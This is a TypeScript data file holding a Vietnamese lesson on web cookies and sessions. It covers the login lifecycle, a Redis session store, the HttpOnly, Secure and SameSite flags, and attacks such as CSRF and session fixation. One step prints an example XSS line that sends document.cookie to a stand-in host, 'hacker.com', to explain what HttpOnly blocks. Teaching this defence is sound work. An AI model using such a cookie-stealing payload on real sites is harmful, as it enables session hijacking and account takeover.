import type { Lesson } from '../../types';

export const m2_05_cookies_session: Lesson = {
  slug: 'm2-05-cookies-session',
  module: 2,
  order: 5,
  code: '2.5',
  title: 'Cookies & Session — làm sao web nhớ bạn đã đăng nhập?',
  subtitle: 'Hiểu trọn vòng đời đăng nhập Set-Cookie ↔ Cookie + Redis Session Store, phân biệt Session vs Persistent Cookie và dựng vững 3 lá chắn bảo mật bắt buộc: HttpOnly, Secure, SameSite.',
  minutes: 22,
  level: 'intermediate',
  simulator: 'cookie-inspector',
  practicalGoal: {
    goal: 'Thiết kế luồng đăng nhập an toàn bằng Session + Cookie, cấu hình chính xác 3 lá chắn bảo mật (`HttpOnly`, `Secure`, `SameSite`) và phòng chống triệt để các lỗi cướp phiên XSS, CSRF và Session Fixation.',
    applications: [
      {
        situation: 'Xây dựng hệ thống Đăng nhập / Giữ phiên / Đăng xuất khỏi mọi thiết bị cho Web & Ngân hàng',
        howYouUseIt: 'Sinh Session ID ngẫu nhiên ≥ 128 bit lưu trong **Redis Session Store**, trả về header `Set-Cookie` có đủ `HttpOnly; Secure; SameSite=Lax/Strict`, và xóa 1 khóa trong Redis để đăng xuất tức thì.',
      },
      {
        situation: 'Debug lỗi "Đăng nhập xong bấm link từ Gmail/Facebook lại bị văng ra màn Login" hoặc "Cookie không gửi sang API subdomain"',
        howYouUseIt: 'Mở DevTools → tab **Application → Cookies** kiểm tra chính xác các cột `Domain`, `Path`, `SameSite`, `Secure` và `Max-Age`.',
      },
      {
        situation: 'Kiểm tra an ninh (Security Audit) trước khi triển khai ứng dụng web ra Internet',
        howYouUseIt: 'Rà soát toàn bộ cookie phiên: bắt buộc regenerate Session ID sau login (chống Session Fixation), bật `HttpOnly` + `Secure` + tiền tố `__Host-` và không bao giờ lưu quyền `is_admin=true` thẳng vào Cookie.',
      },
    ],
    usedBy: ['Backend Developer', 'Frontend Developer', 'Security Engineer', 'QA / Pentester'],
  },
  outcomes: [
    'Giải thích tường tận vòng đời đăng nhập `POST /login` → `Set-Cookie` → trình duyệt tự gửi `Cookie` → tra `Session Store` → `POST /logout`',
    'Hiểu chính xác công dụng và đánh đổi của 6 thuộc tính chuẩn RFC 6265: `HttpOnly`, `Secure`, `SameSite (Strict/Lax/None)`, `Max-Age`, `Path`, `Domain`',
    'Phân biệt rõ Session Cookie vs Persistent Cookie, First-party vs Third-party Cookie, và hiểu giới hạn 4 KB ảnh hưởng tới hiệu năng mạng',
    'Phòng tránh 4 lỗi bảo mật thực tế: rò rỉ XSS, nghe lén Wi-Fi, giả mạo CSRF và tấn công cố định phiên (Session Fixation)',
  ],
  nodes: [
    { id: 'browser', kind: 'browser', label: 'Trình duyệt', sublabel: 'Hộp lưu Cookie (≤ 4 KB)', x: 155, y: 230 },
    { id: 'attacker', kind: 'attacker', label: 'Kẻ tấn công', sublabel: 'XSS / Wi-Fi / CSRF', x: 425, y: 105 },
    { id: 'server', kind: 'server', label: 'Web Server', sublabel: 'Cấp & kiểm tra Cookie', x: 520, y: 270 },
    { id: 'redis', kind: 'cache', label: 'Redis Session Store', sublabel: 's_9f82a1 → {user: An}', x: 840, y: 230 },
  ],
  edges: [
    { from: 'browser', to: 'server', label: 'Cookie / Set-Cookie' },
    { from: 'server', to: 'redis', label: 'SET / GET / DEL' },
    { from: 'attacker', to: 'browser', label: 'Cố đọc / lừa gửi', dashed: true },
  ],
  steps: [
    {
      title: 'Bước 1: Vấn đề — HTTP "mất trí nhớ", vừa đăng nhập xong bấm sang Giỏ hàng bị đá ra ngay!',
      shortTitle: 'Mất trí nhớ',
      phase: 'problem',
      body: 'Như ta đã học ở bài 2.1, `HTTP` hoàn toàn **Stateless**. Request #1 bạn gõ đúng mật khẩu vào `POST /login` — Server gật đầu xác nhận. Nhưng 2 giây sau bạn bấm sang trang `GET /orders`, Server lại hỏi ngược: **`401 — Bạn là ai thế?`** vì không nhớ bạn là ai từ Request #1!',
      visibleNodes: ['browser', 'server'],
      highlight: ['server'],
      packets: [
        { from: 'browser', to: 'server', type: 'request', label: '1. POST /login (Đúng mật khẩu!)' },
        { from: 'browser', to: 'server', type: 'request', label: '2. GET /orders' },
        { from: 'server', to: 'browser', type: 'error', label: '401 — Quên sạch bạn là ai!' },
      ],
      metrics: { 'Bản chất HTTP': 'Stateless', 'Hậu quả': 'Phải đăng nhập lại mỗi cú click' },
    },
    {
      title: 'Bước 2: Giải pháp — Đăng nhập xong, Server tạo Session & phát thẻ `Set-Cookie`',
      shortTitle: 'Tạo Session',
      phase: 'solution',
      body: 'Khi mật khẩu đúng, Server dùng bộ sinh ngẫu nhiên mật mã tạo 1 mã bí mật không thể đoán (`s_9f82a1...` dài ≥ 128 bit), lưu hồ sơ thật `{userId: 42, role: "buyer"}` vào **Redis Session Store**, rồi trả về Response Header **`Set-Cookie: sid=s_9f82a1; Path=/; HttpOnly; Secure; SameSite=Lax`**.',
      visibleNodes: ['browser', 'server', 'redis'],
      highlight: ['server', 'redis'],
      packets: [
        { from: 'browser', to: 'server', type: 'request', label: 'POST /login' },
        { from: 'server', to: 'redis', type: 'event', label: 'SET s_9f82a1 → {user: An}' },
        { from: 'server', to: 'browser', type: 'response', label: 'Set-Cookie: sid=s_9f82a1' },
      ],
      metrics: { 'Trên trình duyệt': 'Chỉ 1 mã ngẫu nhiên', 'Dữ liệu thật': 'Nằm kín ở Redis Server' },
      callouts: [
        {
          kind: 'key',
          text: 'Tuyệt đối **không lưu `userId=42; isAdmin=false`** trực tiếp vào Cookie! Khách chỉ cần mở DevTools sửa `false` thành `true` là chiếm sạch quyền quản trị!',
        },
      ],
    },
    {
      title: 'Bước 3: Trình duyệt cất thẻ vào kho và TỰ ĐỘNG đính kèm ở mọi Request sau!',
      shortTitle: 'Tự gửi Cookie',
      phase: 'solution',
      body: 'Nhận được `Set-Cookie`, Chrome âm thầm cất vào kho lưu trữ gắn với tên miền `shop.vn`. Từ giây phút đó, ở **mọi request tiếp theo** tới `shop.vn` (`/orders`, `/cart`, `/profile`), trình duyệt **TỰ ĐỘNG gắn Request Header `Cookie: sid=s_9f82a1`** mà lập trình viên Frontend không cần viết thêm dòng code nào! Server lấy mã đó tra Redis và biết ngay là bạn An.',
      visibleNodes: ['browser', 'server', 'redis'],
      highlight: ['browser', 'redis'],
      packets: [
        { from: 'browser', to: 'server', type: 'request', label: 'GET /orders + Cookie: sid=s_9f82a1' },
        { from: 'server', to: 'redis', type: 'request', label: 'GET s_9f82a1 → {user: An}' },
        { from: 'server', to: 'browser', type: 'response', label: '200 OK (Đơn hàng của An ✓)' },
      ],
      metrics: { 'Tự động gửi': 'Mọi request cùng domain', 'Giới hạn': '≤ 4 KB / cookie' },
    },
    {
      title: 'Bước 4: Tuổi thọ Cookie — Session Cookie vs Persistent Cookie (`Max-Age`)',
      shortTitle: 'Tuổi thọ Max',
      phase: 'setup',
      body: 'Tại sao có web đóng Chrome mở lại là mất đăng nhập, còn Shopee/Facebook tắt máy hôm sau mở lại vẫn còn? Nếu `Set-Cookie` **không đặt `Max-Age` / `Expires`**, đó là **Session Cookie** (chỉ sống trong RAM trình duyệt, đóng hết cửa sổ là xóa). Nếu đặt **`Max-Age=604800`** (7 ngày = 604.800 giây), nó trở thành **Persistent Cookie** được lưu xuống ổ đĩa!',
      visibleNodes: ['browser', 'server'],
      highlight: ['browser'],
      packets: [
        { from: 'server', to: 'browser', type: 'response', label: 'Max-Age=604800 → Lưu 7 ngày' },
      ],
      metrics: { 'Không Max-Age': 'Mất khi đóng trình duyệt', 'Có Max-Age': 'Bền bỉ xuống ổ đĩa' },
    },
    {
      title: 'Bước 5: Lá chắn bảo mật #1 — `HttpOnly` chặn đứng kẻ xấu đọc trộm qua XSS!',
      shortTitle: 'Lá chắn XSS',
      phase: 'solution',
      body: 'Nếu website lỡ có lỗ hổng **XSS** (kẻ tấn công chèn được đoạn mã JavaScript chạy trên máy nạn nhân), đoạn mã đó sẽ chạy `fetch("https://hacker.com?c=" + document.cookie)` để ăn cắp mã phiên `sid`! Khi bạn gắn cờ **`HttpOnly`**, trình duyệt khóa kín không cho JavaScript đọc thấy cookie đó qua `document.cookie` — kẻ tấn công nhìn thấy chuỗi rỗng!',
      visibleNodes: ['browser', 'attacker', 'server'],
      highlight: ['attacker', 'browser'],
      packets: [
        { from: 'attacker', to: 'browser', type: 'error', label: 'JS độc: đọc document.cookie!' },
        { from: 'browser', to: 'attacker', type: 'event', label: 'HttpOnly CHẶN! Trả chuỗi rỗng' },
      ],
      metrics: { 'Lá chắn #1': 'HttpOnly', 'Ngăn chặn': 'Đọc trộm Cookie qua XSS' },
      callouts: [
        {
          kind: 'good',
          text: 'Mọi Session Cookie và Refresh Token Cookie **100% BẮT BUỘC phải bật `HttpOnly`** — không bao giờ có ngoại lệ!',
        },
      ],
    },
    {
      title: 'Bước 6: Lá chắn bảo mật #2 — `Secure` cấm gửi Cookie qua đường `http://` không mã hóa!',
      shortTitle: 'Secure HTTPS',
      phase: 'solution',
      body: 'Giả sử bạn ngồi quán cà phê Wi-Fi công cộng và vô tình bấm vào 1 link `http://shop.vn` (thiếu chữ `s`). Nếu Cookie thiếu cờ **`Secure`**, trình duyệt vẫn hồn nhiên gửi nguyên văn `Cookie: sid=s_9f82a1` dạng chữ rõ qua sóng Wi-Fi cho hacker bắt gọn! Cờ **`Secure`** ép trình duyệt **chỉ gửi Cookie khi đường truyền là `https://` đã mã hóa TLS**.',
      visibleNodes: ['browser', 'attacker', 'server'],
      highlight: ['attacker', 'server'],
      packets: [
        { from: 'browser', to: 'server', type: 'request', label: 'Chỉ gửi qua HTTPS (TLS) ✓' },
        { from: 'attacker', to: 'browser', type: 'error', label: 'Nghe lén Wi-Fi HTTP → Không có Cookie!' },
      ],
      metrics: { 'Lá chắn #2': 'Secure', 'Bắt buộc': 'Chỉ truyền trên HTTPS' },
    },
    {
      title: 'Bước 7: Lá chắn bảo mật #3 — `SameSite` (`Strict` vs `Lax` vs `None`) chống tấn công CSRF!',
      shortTitle: 'Chống CSRF',
      phase: 'solution',
      body: 'Kẻ xấu dựng trang `tang-qua-free.com` chứa form ẩn tự động bắn `POST https://bank.vn/transfer` — vì trình duyệt hay tự gửi kèm Cookie theo tên miền đích, nạn nhân bị chuyển tiền oan (**tấn công CSRF**)! **`SameSite=Strict`** chặn sạch mọi gửi cookie từ trang ngoài (chuẩn Ngân hàng). **`SameSite=Lax`** chặn mọi POST ẩn từ trang ngoài nhưng vẫn cho giữ đăng nhập khi bấm link `GET` từ Facebook/Gmail (chuẩn Shopee)!',
      visibleNodes: ['browser', 'attacker', 'server'],
      highlight: ['attacker', 'browser'],
      packets: [
        { from: 'attacker', to: 'browser', type: 'error', label: 'Form ẩn POST → bank.vn/transfer' },
        { from: 'browser', to: 'server', type: 'event', label: 'SameSite=Lax: Gỡ bỏ Cookie! → Chặn CSRF ✓' },
      ],
      metrics: { 'Strict': 'Ngân hàng (chặt nhất)', 'Lax': 'Bán hàng (cân bằng UX)', 'None': 'Bắt buộc kèm Secure' },
      callouts: [
        {
          kind: 'myth',
          title: 'Đừng đặt `SameSite=None` mà quên `Secure`!',
          text: 'Chrome và Firefox hiện đại **từ chối lưu hoàn toàn** mọi cookie có `SameSite=None` nếu thiếu cờ `Secure` (bắt buộc chạy HTTPS)!',
        },
      ],
    },
    {
      title: 'Bước 8: Siêu năng lực của Session — Đăng xuất & Thu hồi phiên tức thì trong 1 mili-giây!',
      shortTitle: 'Thu hồi ngay',
      phase: 'solution',
      body: 'Giả sử bạn lỡ quên đăng xuất ở máy tính công ty hoặc nghi tài khoản bị chiếm. Chỉ cần bấm **"Đăng xuất khỏi mọi thiết bị"**, Server lập tức chạy lệnh **`DEL s_9f82a1`** xóa khóa trong Redis và gửi `Set-Cookie: sid=; Max-Age=0` xóa trên trình duyệt. Kẻ đang cầm trộm mã `s_9f82a1` bị đá văng ngay trong **1 mili-giây**!',
      visibleNodes: ['browser', 'server', 'redis'],
      highlight: ['server', 'redis'],
      packets: [
        { from: 'browser', to: 'server', type: 'request', label: 'POST /logout' },
        { from: 'server', to: 'redis', type: 'error', label: 'DEL s_9f82a1 (Vô hiệu hóa ngay!)' },
        { from: 'server', to: 'browser', type: 'response', label: 'Set-Cookie: sid=; Max-Age=0' },
      ],
      metrics: { 'Thu hồi phiên': 'Tức thì (< 1 ms)', 'Ưu thế': 'Vượt trội hơn JWT thuần' },
      callouts: [
        {
          kind: 'changed',
          text: 'Đừng quên quy tắc **Session Regeneration**: ngay sau khi đăng nhập thành công, luôn **xóa `sid` cũ và cấp 1 `sid` mới tinh** để triệt tiêu tấn công Session Fixation!',
        },
      ],
    },
    {
      title: 'Bước 9: Tóm tắt bài 2.5 — Thực nghiệm tấn công XSS/CSRF trên Cookie Inspector',
      shortTitle: 'Tóm tắt 2.5',
      phase: 'recap',
      body: 'Bạn đã nắm trọn trái tim của cơ chế đăng nhập web: **Cookie chỉ giữ 1 mã ngẫu nhiên vô nghĩa**, **Session Store giữ dữ liệu thật trên Server**, và **3 lá chắn `HttpOnly + Secure + SameSite`** bảo vệ trước XSS, nghe lén và CSRF. Sang Tab ④ dùng ngay **Cookie Inspector** thử nghiệm bật/tắt 3 lá chắn này!',
      visibleNodes: ['browser', 'attacker', 'server', 'redis'],
      packets: [
        { from: 'server', to: 'browser', type: 'response', label: 'HttpOnly; Secure; SameSite=Lax ✓' },
      ],
      metrics: { 'Thực hành': 'Cookie Inspector + Node.js Lab', 'Bài tiếp': '2.6 HTTPS & TLS' },
    },
  ],
  theory: {
    intro:
      'Cookie là một phát minh cực kỳ nhỏ bé (giới hạn chỉ khoảng 4 KB mỗi chiếc) nhưng lại gánh vác toàn bộ chức năng đăng nhập, giỏ hàng và giữ phiên trên khắp Internet. Hiểu sâu sự phối hợp giữa **Cookie phía trình duyệt**, **Session Store phía máy chủ** và **6 thuộc tính chuẩn RFC 6265** là ranh giới rõ rệt giữa một trang web dễ bị hack và một hệ thống đạt chuẩn ngân hàng.',
    beginnerAnalogy: {
      headline: 'Cookie & Session giống hệt chiếc "Thẻ gửi xe" ở trung tâm thương mại!',
      story:
        'Hãy hình dung toàn bộ quá trình đăng nhập giống như bạn chạy xe vào gửi tại trung tâm thương mại:\n- **Đăng nhập thành công (`POST /login`):** Bảo vệ đưa chiếc xe quý giá của bạn (dữ liệu thật: `userId`, số dư, quyền hạn Admin) vào cất kỹ trong bãi giữ xe riêng (`Redis Session Store`), ghi vào sổ: *"Thẻ số `s_9f82a1` = xe của anh An"*, rồi trao cho bạn **1 chiếc thẻ nhựa nhỏ chỉ in đúng dãy số ngẫu nhiên `s_9f82a1`** (`Cookie`).\n- **Không ghi mật khẩu lên thẻ:** Chiếc thẻ nhựa KHÔNG chứa cả chiếc xe, cũng không ghi "Anh An là VIP Admin" lên mặt thẻ — nếu lỡ làm rơi thẻ, người nhặt không đọc ra được thông tin cá nhân, và bạn chỉ cần báo bảo vệ **gạch tên mã `s_9f82a1` trong sổ (`DEL` Redis)** là chiếc thẻ rơi lập tức biến thành mảnh nhựa vô giá trị!\n- **3 lá chắn bảo vệ chiếc thẻ:**\n  - **`HttpOnly`** = bỏ thẻ vào ví chống chụp trộm mã vạch từ xa (chặn mã JavaScript XSS đọc `document.cookie`).\n  - **`Secure`** = chỉ cho phép rút thẻ đưa bảo vệ trong phòng kín có cửa khóa (`https://`), tuyệt đối không giơ thẻ giữa ngã tư đông người (`http://`).\n  - **`SameSite`** = chỉ xuất trình thẻ khi chính bạn tự bước qua cổng trung tâm thương mại, không đưa thẻ nếu bị kẻ gian ngoài đường lừa kéo tay (`CSRF`)!',
      mapping: [
        { realLife: 'Thẻ gửi xe in mã số ngẫu nhiên trên tay bạn', techConcept: '`Cookie` (`sid=s_9f82a1`)', meaning: 'Mẩu văn bản nhỏ (≤ 4 KB) trình duyệt lưu và tự động gửi kèm mọi HTTP request tới domain đích.' },
        { realLife: 'Bãi giữ xe & sổ đối chiếu "Thẻ #9f82a1 = anh An"', techConcept: 'Session Store (`Redis` / `DB`)', meaning: 'Nơi lưu trữ an toàn thông tin người dùng, quyền hạn và trạng thái phiên phía Server.' },
        { realLife: 'Ví chống máy ảnh chụp trộm mã thẻ từ xa', techConcept: '`HttpOnly`', meaning: 'Khóa hoàn toàn quyền đọc/ghi cookie từ `document.cookie` của JavaScript (giảm hại khi bị XSS).' },
        { realLife: 'Chỉ xuất trình thẻ bên trong phòng kín khóa cửa', techConcept: '`Secure`', meaning: 'Chỉ cho phép trình duyệt truyền Cookie qua kết nối `https://` đã mã hóa TLS.' },
        { realLife: 'Không chìa thẻ khi bị kẻ lạ ngoài đường lừa bấm', techConcept: '`SameSite=Lax` / `Strict`', meaning: 'Ngăn trình duyệt tự động gắn Cookie trong các request giả mạo từ website khác (chống CSRF).' },
      ],
    },
    sections: [
      {
        heading: '1. Nhìn tận mắt chuỗi HTTP thô của vòng đời Đăng nhập → Truy cập → Đăng xuất',
        paragraphs: [
          'Để thấy mọi thứ hoàn toàn minh bạch không có chút "ma thuật" nào, hãy theo dõi đúng 3 cặp Request/Response diễn ra trên đường dây khi bạn đăng nhập vào một website:',
        ],
        code: {
          language: 'http',
          caption: 'Vòng đời chuẩn của Session Cookie (RFC 6265bis)',
          content: `=== 1. ĐĂNG NHẬP THÀNH CÔNG ===
> POST /api/login HTTP/1.1
> Host: shop.vn
> Content-Type: application/json
>
> {"email":"an@shop.vn","password":"***"}

< HTTP/1.1 200 OK
< Set-Cookie: __Host-sid=9f82a1c4d7e3b056a812f4e9c1d3b5a7; Path=/; Max-Age=604800; HttpOnly; Secure; SameSite=Lax
< Content-Type: application/json
<
< {"ok":true}

=== 2. CÁC REQUEST SAU (TRÌNH DUYỆT TỰ ĐỘNG GẮN COOKIE) ===
> GET /api/orders HTTP/1.1
> Host: shop.vn
> Cookie: __Host-sid=9f82a1c4d7e3b056a812f4e9c1d3b5a7

< HTTP/1.1 200 OK
< Content-Type: application/json
<
< {"orders":[{"id":8899,"total":450000}]}

=== 3. ĐĂNG XUẤT (XÓA TRÊN REDIS + XÓA TRÊN TRÌNH DUYỆT) ===
> POST /api/logout HTTP/1.1
> Host: shop.vn
> Cookie: __Host-sid=9f82a1c4d7e3b056a812f4e9c1d3b5a7

< HTTP/1.1 204 No Content
< Set-Cookie: __Host-sid=; Path=/; Max-Age=0; HttpOnly; Secure; SameSite=Lax`,
        },
        bullets: [
          '**Lưu ý 2 tên Header khác nhau:** Chiều Server → Client là **`Set-Cookie`** (có thể lặp lại nhiều dòng nếu phát nhiều cookie, kèm đầy đủ thuộc tính bảo mật). Chiều Client → Server là **`Cookie`** (gộp chung 1 dòng dạng `a=1; b=2` — **KHÔNG gửi lại các cờ `HttpOnly`/`Secure`/`Max-Age`**!).',
          '**Mẹo Senior với tiền tố `__Host-`:** Khi đặt tên cookie bắt đầu bằng `__Host-` (như `__Host-sid`), trình duyệt tự áp dụng quy tắc khóa cứng: bắt buộc có `Secure`, `Path=/`, và KHÔNG được đặt `Domain` — chặn đứng hoàn toàn việc một subdomain bị hack (`blog.shop.vn`) ghi đè cookie độc hại lên domain chính (`shop.vn`)!',
        ],
      },
      {
        heading: '2. Bảng giải phẫu 6 thuộc tính chuẩn của `Set-Cookie` (RFC 6265)',
        paragraphs: [
          'Mỗi thuộc tính đằng sau dấu chấm phẩy `;` trong `Set-Cookie` điều khiển một khía cạnh sống còn về phạm vi gửi, tuổi thọ và lớp giáp bảo mật:',
        ],
        table: {
          headers: ['Thuộc tính', 'Tác dụng chính xác', 'Cấu hình khuyên dùng cho Session Cookie'],
          rows: [
            ['`HttpOnly`', 'Ẩn hoàn toàn Cookie khỏi `document.cookie` trong JavaScript trình duyệt', '**Bắt buộc bật** — giảm thiệt hại nếu lỡ dính XSS'],
            ['`Secure`', 'Chỉ gửi Cookie khi giao thức là `https://` (ngoại lệ nhỏ: `localhost` lúc dev)', '**Bắt buộc bật** trên mọi môi trường HTTPS/Production'],
            ['`SameSite`', 'Kiểm soát việc trình duyệt có tự gắn Cookie khi request phát sinh từ trang ngoài (cross-site) hay không', '`Lax` (mặc định Chrome, chuẩn cho Web bán hàng/MXH) hoặc `Strict` (chuẩn Ngân hàng/Admin)'],
            ['`Max-Age` / `Expires`', 'Thời gian sống tính bằng giây (ví dụ `Max-Age=604800` = 7 ngày). Nếu bỏ trống = **Session Cookie** (xóa khi đóng hết trình duyệt)', 'Ngân hàng: `900`–`1800`s (15–30 phút); Bán hàng: `604800`s (7 ngày). Ưu tiên `Max-Age` hơn `Expires` vì không phụ thuộc đồng hồ máy khách'],
            ['`Path`', 'Chỉ gửi Cookie cho các đường dẫn bắt đầu bằng tiền tố này', '`Path=/` (dùng xuyên suốt website) hoặc `Path=/api/auth` (riêng Refresh Token)'],
            ['`Domain`', 'Chỉ định miền áp dụng. **Bỏ trống** (host-only) chỉ gửi đúng domain hiện tại — an toàn hơn nhiều so với ghi `Domain=shop.vn` (mở cho mọi subdomain)!', '**Bỏ trống** trừ khi thực sự cần chia sẻ đăng nhập giữa `shop.vn` và `api.shop.vn`'],
          ],
        },
      },
      {
        heading: '3. So sánh chi tiết 3 chế độ của `SameSite`: `Strict` vs `Lax` vs `None`',
        paragraphs: [
          'Rất nhiều kỹ sư mất hàng giờ debug lỗi mất đăng nhập hoặc lỗi thanh toán chỉ vì chưa hiểu chính xác sự khác nhau giữa 3 giá trị của `SameSite`:',
        ],
        table: {
          headers: ['Giá trị `SameSite`', 'Click link `GET` từ Facebook / Gmail vào web bạn', 'Form ẩn `POST` từ trang lừa đảo gửi sang web bạn', 'Trường hợp sử dụng thực tế'],
          rows: [
            ['`Strict`', '**KHÔNG** gửi Cookie (người dùng bị hỏi đăng nhập lại!)', '**KHÔNG** gửi Cookie (chặn CSRF 100%)', 'Internet Banking, Cổng thanh toán, Hệ thống quản trị nội bộ mật.'],
            ['`Lax`', '**CÓ** gửi Cookie (vẫn giữ nguyên đăng nhập mượt mà ✓)', '**KHÔNG** gửi Cookie (chặn CSRF dạng POST ✓)', 'Mặc định thông minh của Chrome; lý tưởng cho Shopee, Facebook, Tin tức, SaaS.'],
            ['`None; Secure`', '**CÓ** gửi Cookie', '**CÓ** gửi Cookie (phải tự gắn CSRF Token riêng!)', 'Nhúng iframe thanh toán, SSO đa tên miền, widget tích hợp giữa 2 công ty khác domain.'],
          ],
        },
      },
      {
        heading: '4. First-party Cookie vs Third-party Cookie & giới hạn hiệu năng 4 KB',
        paragraphs: [
          'Cookie được cấp bởi chính tên miền trên thanh địa chỉ bạn đang mở (ví dụ bạn vào `shopee.vn` và nhận cookie của `shopee.vn`) gọi là **First-party Cookie** — dùng cho đăng nhập, giỏ hàng, tùy chọn giao diện tối/sáng và hoàn toàn lành mạnh.',
          'Ngược lại, khi `vnexpress.net` nhúng 1 khung quảng cáo từ `ads.tracker.com` và tên miền đó gắn cookie lên máy bạn để theo dõi bạn đi từ trang báo sang trang bán giày rồi hiện quảng cáo giày đúng loại đó, đó gọi là **Third-party Cookie** (hiện Safari và Firefox đã chặn mặc định, Chrome cũng đang hạn chế mạnh).',
          'Về hiệu năng, theo chuẩn RFC 6265 mỗi cookie bị giới hạn tối đa khoảng **4.096 byte (4 KB)**, và quan trọng hơn: **trình duyệt gửi đính kèm TOÀN BỘ Cookie phù hợp trên MỌI request** tới tên miền đó!',
          'Nếu bạn lưu 3 KB dữ liệu lộn xộn vào Cookie của `shop.vn` và trang chủ tải 60 file ảnh/CSS từ chính `shop.vn`, bạn vừa lãng phí `60 × 3 KB = 180 KB` dữ liệu Upload thừa thãi ở mỗi lần mở trang (lưu ý băng thông Upload trên 4G luôn chậm hơn Download rất nhiều!). Vì vậy Cookie phiên chỉ nên lưu 1 mã định danh ngắn ~32 byte, còn ảnh/CSS/JS tĩnh nên đặt trên một **domain CDN riêng không gắn Cookie (cookie-free domain)** như `static.shopcdn.vn`.',
        ],
      },
    ],
    edgeCases: [
      {
        title: 'Tấn công Session Fixation (Cố định mã phiên trước khi đăng nhập)',
        scenario: 'Server tạo sẵn 1 `sid=abc123` khi khách vãng lai chưa đăng nhập vào trang chủ. Khi khách đăng nhập thành công, Server chỉ cập nhật `redis[abc123] = userAn` mà **giữ nguyên mã `abc123` cũ**.',
        impact: 'Kẻ tấn công gài sẵn `sid=abc123` vào máy nạn nhân (qua link cũ hoặc máy tính công cộng); ngay khoảnh khắc nạn nhân nhập mật khẩu đăng nhập xong, kẻ tấn công dùng đúng `abc123` đó nhảy thẳng vào tài khoản nạn nhân!',
        mitigation: 'Bắt buộc **tạo mới hoàn toàn Session ID (Session Regeneration)** ngay tại thời điểm đăng nhập thành công hoặc nâng quyền (như đổi mật khẩu), đồng thời xóa bỏ Session ID cũ khỏi Redis.',
      },
      {
        title: 'Cookie kích thước lớn gắn trên domain phục vụ luôn ảnh tĩnh làm chậm nghẽn 4G',
        scenario: 'Lập trình viên lưu cả danh sách lịch sử 30 sản phẩm đã xem (nặng 3,5 KB) vào Cookie đặt `Domain=shop.vn`, trong khi toàn bộ ảnh/JS/CSS cũng nằm dưới `shop.vn` hoặc `img.shop.vn`.',
        impact: 'Mỗi một trong 80 request tải ảnh nhỏ đều phải đính kèm 3,5 KB Cookie upload lên server (tổng cộng gần 280 KB upload rác mỗi lần chuyển trang), khiến mạng 4G giật lag rõ rệt.',
        mitigation: 'Chỉ lưu duy nhất 1 mã Session ID ngắn (32–64 byte) trong Cookie; dữ liệu UI/lịch sử xem để ở `localStorage` hoặc Database; tách ảnh/CSS/JS ra một tên miền CDN hoàn toàn độc lập không ăn Cookie.',
      },
      {
        title: 'Cổng thanh toán chuyển hướng ngược về bằng `POST` làm mất Cookie `SameSite=Lax`!',
        scenario: 'Khách hàng thanh toán xong trên cổng `pay.vnpay.vn`, cổng thanh toán gửi lệnh **form `POST`** đẩy trình duyệt quay lại `https://shop.vn/payment/callback`. Vì `shop.vn` đặt `SameSite=Lax`, trình duyệt **không gửi kèm Cookie đăng nhập** trong cú `POST` cross-site này!',
        impact: 'Trang kết quả thanh toán của `shop.vn` tưởng khách chưa đăng nhập và đẩy thẳng về màn hình Login thay vì hiện "Thanh toán thành công!" khiến khách hoảng loạn tưởng mất tiền.',
        mitigation: 'Dùng chuyển hướng **`GET`** cho URL quay lại (`returnUrl`) kèm mã giao dịch đối soát ở Backend (hoặc dùng Webhook server-to-server cập nhật trạng thái đơn độc lập với cookie trình duyệt).',
      },
      {
        title: 'Lỗ hổng Subdomain Takeover / Ghi đè Cookie (Cookie Tossing)',
        scenario: 'Công ty có trang tiếp thị cũ `promo.shop.vn` bị hacker chiếm quyền. Hacker từ `promo.shop.vn` gửi `Set-Cookie: sid=ma_cua_hacker; Domain=shop.vn` ghi đè sang trang chính `app.shop.vn`!',
        impact: 'Trình duyệt gửi cookie giả mạo của hacker lên trang chính `app.shop.vn` gây ra Session Fixation hoặc lỗi xác thực.',
        mitigation: 'Đặt tên cookie với tiền tố bảo vệ chuẩn trình duyệt **`__Host-sid`** (cấm đặt thuộc tính `Domain`, bắt buộc `Secure` và `Path=/`) để cô lập tuyệt đối Cookie cho đúng duy nhất origin hiện tại.',
      },
    ],
    juniorVsSenior: [
      {
        topic: 'Lưu thông tin gì bên trong giá trị của Cookie?',
        junior: 'Lưu thẳng `user_id=5; role=user` (hoặc Base64 của JSON user) vào Cookie cho đỡ phải tra Redis/Database.',
        senior: 'Chỉ lưu 1 **Opaque Session ID ngẫu nhiên ≥ 128 bit** (sinh bằng `crypto.randomBytes(32)` — không thể đoán mò) trong Cookie; toàn bộ danh tính và quyền hạn (`role`, `permissions`) luôn tra trực tiếp từ Redis Session Store phía Server.',
      },
      {
        topic: 'Phòng vệ trước lỗ hổng XSS khi đã bật `HttpOnly`',
        junior: 'Nghĩ đã bật cờ `HttpOnly` là website miễn nhiễm hoàn toàn với XSS, không cần lo lọc dữ liệu đầu vào nữa.',
        senior: 'Hiểu `HttpOnly` chỉ ngăn hacker **đọc trộm chuỗi `sid`** mang về máy riêng, chứ mã JS độc đang chạy trong trình duyệt nạn nhân vẫn có thể gọi `fetch("/api/change-email", { method: "POST" })` và trình duyệt vẫn TỰ gắn Cookie `HttpOnly` đi kèm! Phải kết hợp `HttpOnly` + vá triệt để XSS + `CSP`.',
      },
      {
        topic: 'Quản lý thời hạn sống của phiên đăng nhập',
        junior: 'Chỉ đặt `Max-Age=2592000` (30 ngày) phía trình duyệt mà không đặt TTL (hạn tự hủy) trên Redis/Database.',
        senior: 'Luôn đặt hạn hết hạn **ở cả 2 phía**: `Max-Age` trên trình duyệt VÀ **Redis TTL** (cả Idle Timeout — tự hết hạn nếu không dùng 30 phút — lẫn Absolute Timeout — bắt buộc login lại sau 7 ngày) để không ai dùng lại được cookie cũ đã copy từ trước.',
      },
      {
        topic: 'Chọn giữa `SameSite=Strict` và `SameSite=Lax`',
        junior: 'Bật đại `SameSite=Strict` cho web thương mại điện tử vì nghe nói "Strict an toàn nhất".',
        senior: 'Cân nhắc đúng bài toán UX vs Security: chọn `SameSite=Lax` cho Web bán hàng/MXH để khách bấm link từ Zalo/Facebook/Email vẫn giữ đăng nhập mượt mà mà vẫn chặn CSRF POST; dành `SameSite=Strict` cho Internet Banking và trang quản trị mật.',
      },
    ],
    myths: [
      {
        myth: 'Cookie là phần mềm gián điệp hoặc virus tự cài vào ổ cứng máy tính.',
        truth: 'Cookie hoàn toàn không phải chương trình thực thi — nó chỉ là **một dòng văn bản thuần** (tối đa 4 KB) lưu trong cơ sở dữ liệu nhỏ của trình duyệt. Thứ khiến quảng cáo "bám đuổi" bạn là **Third-party Cookie** của các mạng quảng cáo nhúng trên nhiều website.',
      },
      {
        myth: 'Nếu chỉ xóa Cookie ở trình duyệt là đã đảm bảo an toàn khi đăng xuất.',
